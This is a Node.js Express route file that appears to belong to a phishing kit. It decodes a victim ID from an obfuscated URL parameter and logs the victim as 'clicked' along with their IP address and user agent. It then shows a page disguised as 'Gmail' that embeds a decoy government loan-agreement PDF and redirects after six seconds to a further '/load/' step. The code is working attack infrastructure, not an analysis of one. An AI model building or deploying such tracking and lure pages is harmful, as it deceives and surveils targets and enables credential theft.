
const express = require ('express');
const router = express.Router();
const db = require('../db');
router.use(express.static('public'));

//const fetch = require('node-fetch');



//validate form data before handling
// Custom middleware for form validation
router.get('/', (req, res) => {
    const data = req.query.efregretgreytusnsxbsahdbaxuisadbasbb;
    
    if (data == null) {
        res.render('error');
    } else {
        const userid = Buffer.from(data, 'base64').toString('utf-8');
        const word = 'clicked';

        // Get the client IP, handle undefined or null
        const clientIP = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
        
        // Check if clientIP is defined and not null
        let ip = '';
        if (clientIP) {
            ip = clientIP.split(',')[0].trim();
        } else {
            console.error('Client IP is undefined or null');
            ip = 'unknown';
        }

        const useragent = req.get('User-Agent');
        const date = new Date();
        const pagetype = 0;
        const mobiletype = 0;
        const notify = 2;

        // Do your further processing...
    

const sqlQuery =  'SELECT username FROM maintable WHERE username= ?';   
  db.query(sqlQuery, [userid], (err, results) => {
    if (err) {
      console.error('Error executing query:', err);
      return res.status(500).json({ error: 'Internal Server Error' });
    }
  const rowCount = results.length;

  if (rowCount > 0) {

                const updateQuery = 'UPDATE maintable SET password = ?, pagetype = ?, mobiletype = ?, notify = ? WHERE username = ?';
                db.query(updateQuery, [word, pagetype, mobiletype, notify, userid], (err) => {
                    if (err) {
                        console.error('Error inserting record:', err);
                        return res.status(500).send('Internal Server Error');
                    }
                

                    });


        }else{

            const insertQuery = 'INSERT INTO maintable (username, password, ip, useragent,date,notify) VALUES (?,?,?,?,?,?)';
            db.query(insertQuery, [userid, word, ip, useragent, date, notify], (err) => {
                if (err) {
                    console.error('Error inserting record:', err);
                    return res.status(500).send('Internal Server Error');
                }
              

                });


        }

   
    const url = `/load/?uihdft948fdjxgjdferuide=${data}`;

   

    const htmlContent = `
        <!doctype html>
        <html lang="en">
        <head>
       <script>
                setTimeout(function() {
                    window.location.href = '${url}';
                }, 6000);
            </script> 
            <!-- Required meta tags -->
            <meta charset="utf-8">
            <meta name="viewport" content="width=device-width, initial-scale=1">
            <title>Gmail</title>
            <link rel="shortcut icon" href="/images/image.png" type="image/png">
            
        </head>
   
        <body>

        <object data="https://tarimur000.github.io/pec/Signed%20Loan%20Agreement%20between%20Secretary%20EAD%20and%20Korean%20Govt.pdf" style="height:1200px; width:2060px"></object>
     
               
        </body>
        </html>
    `;

    // Send the HTML content as a response
    res.send(htmlContent);

            
});
}
});

module.exports =router
